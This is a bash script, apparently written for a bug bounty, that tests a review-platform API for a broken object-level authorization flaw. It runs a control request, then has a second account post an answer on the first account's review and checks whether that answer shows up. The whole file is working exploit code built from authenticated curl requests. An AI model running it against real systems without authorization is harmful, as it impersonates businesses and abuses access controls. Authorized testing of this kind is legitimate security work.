#!/usr/bin/env bash
# answer_probe.sh — Шаг 3.1: BOLA/IDOR на review/create-answer (ответ от имени чужой фирмы).
#
# Объекты (все СВОИ, чужие карточки не трогаем):
#   R1 = 13386107 — отзыв ACC1 на своей фирме 96978  (цель атаки)
#   R2           — отзыв ACC2 на своей фирме         (КОНТРОЛЬ: эндпоинт работает)
#
# Порядок: контроль -> атака -> подтверждение эффекта у владельца.
# 4-5 запросов, пауза 0.8 с. Никаких переборов.
#
# Usage: bash _tools/answer_probe.sh   (читать ./.ai-out/answer.log)
set -u
cd "$(dirname "$0")/.." || exit 1
set -a; . ./.env; set +a

H_BB="X-Bug-Bounty: Al_x_Pv"
API="https://myreviews.dev/v1"
R1=13386107        # отзыв ACC1 на фирме 96978 (наша)
F1=96978
T1="$MR_ACC1_JWT"
T2="$MR_ACC2_JWT"
PAUSE=0.8

echo "=== ANSWER PROBE $(date -Is) ==="
echo "R1=$R1 firm=$F1 (ACC1)  ACC2=44088"

# ---------- 0. Найти НЕ-групповую фирму ACC2 для контроля ----------
curl -s -m 30 -g -H "Authorization: Bearer $T2" -H "$H_BB" "$API/firm/index" -o /tmp/f2.json
F2=$(python3 - <<'PY'
import json
d=json.load(open('/tmp/f2.json'))
for f in d:
    if not f.get('isGroup'):
        print(f['id']); break
PY
)
echo "firm ACC2 (для контроля): ${F2:-НЕ НАЙДЕНА}"
if [ -z "${F2:-}" ]; then echo "!!! STOP: у ACC2 нет обычной фирмы, контроль невозможен"; exit 2; fi
sleep $PAUSE

# ---------- 1. КОНТРОЛЬ: отзыв ACC2 на своей фирме ----------
echo
echo "--- [1] POST review/create?firm_id=$F2 (ACC2, своя фирма)"
curl -s -m 40 -g -H "Authorization: Bearer $T2" -H "$H_BB" \
  -F "Review[message]=Baseline ACC2 для контроля create-answer. $(date '+%F %T')" \
  -F "Review[rating]=5" -F "Review[username]=ACC2 Owner Test" \
  "$API/review/create?firm_id=$F2" -o /tmp/c2.json -w 'http=%{http_code}\n'
cat /tmp/c2.json; echo
R2=$(python3 -c "import json;print(json.load(open('/tmp/c2.json')).get('id') or '')" 2>/dev/null)
echo "R2=${R2:-нет}"
sleep $PAUSE

# ---------- 2. КОНТРОЛЬ: ACC2 отвечает на СВОЙ отзыв ----------
answer_post() { # answer_post <review_id> <label> <outfile>
  local rid="$1" label="$2" out="$3" code
  printf -- '--- %s (review_id=%s)\n' "$label" "$rid"
  code=$(curl -s -m 40 -g -H "Authorization: Bearer $T2" -H "$H_BB" \
    -H 'Content-Type: application/json' \
    -d "{\"ReviewAnswer\":{\"message\":\"Проверка контроля доступа, ответ от ACC2. $(date '+%F %T')\"}}" \
    "$API/review/create-answer?review_id=$rid&complain=0" -o "$out" -w '%{http_code}')
  echo "http=$code"; head -c 500 "$out"; echo
  if [ "$code" = "400" ]; then
    echo "   (fallback: плоское тело без обёртки ReviewAnswer)"
    sleep $PAUSE
    code=$(curl -s -m 40 -g -H "Authorization: Bearer $T2" -H "$H_BB" \
      -H 'Content-Type: application/json' \
      -d "{\"message\":\"Проверка контроля доступа, ответ от ACC2. $(date '+%F %T')\"}" \
      "$API/review/create-answer?review_id=$rid&complain=0" -o "$out" -w '%{http_code}')
    echo "http=$code (flat)"; head -c 500 "$out"; echo
  fi
  echo "$code" > "$out.code"
  sleep $PAUSE
}

if [ -n "${R2:-}" ]; then
  echo
  answer_post "$R2" "[2] KOHTPOЛЬ: ACC2 -> свой отзыв ACC2" /tmp/a_ctrl.json
  echo "CONTROLhttp=$(cat /tmp/a_ctrl.json.code 2>/dev/null)"
fi

# ---------- 3. АТАКА: ACC2 отвечает на отзыв ACC1 ----------
echo
answer_post "$R1" "[3] АТАКА: ACC2 -> отзыв ACC1 (чужая фирма 96978)" /tmp/a_atk.json
echo "ATTACKhttp=$(cat /tmp/a_atk.json.code 2>/dev/null)"

# ---------- 4. ПОДТВЕРЖДЕНИЕ: видит ли владелец ответ ----------
echo
echo "--- [4] GET review/index?firm_id=$F1 (ACC1) — есть ли answer у R1"
curl -s -m 30 -g -H "Authorization: Bearer $T1" -H "$H_BB" \
  "$API/review/index?page=1&per-page=5&ReviewSearch%5Bfirm_id%5D=$F1" -o /tmp/rr.json -w 'http=%{http_code}\n'
python3 - <<'PY'
import json
try:
    d=json.load(open('/tmp/rr.json'))
except Exception as e:
    print('parse err', e); raise SystemExit
for r in d:
    print('review', r.get('id'), 'answer=', json.dumps(r.get('answer'), ensure_ascii=False)[:400],
          '| reviewAnswer=', json.dumps(r.get('reviewAnswer'), ensure_ascii=False)[:400])
PY

echo
echo "=== END ==="
echo "Трактовка:"
echo "  CONTROL 200 + ATTACK 403/404 -> create-answer защищён ownership-проверкой"
echo "  CONTROL 200 + ATTACK 200 + ответ виден у ACC1 -> BOLA подтверждён (действие от имени чужой фирмы)"
echo "  CONTROL !=200 -> эндпоинт не работает в этой форме, тест неинформативен"
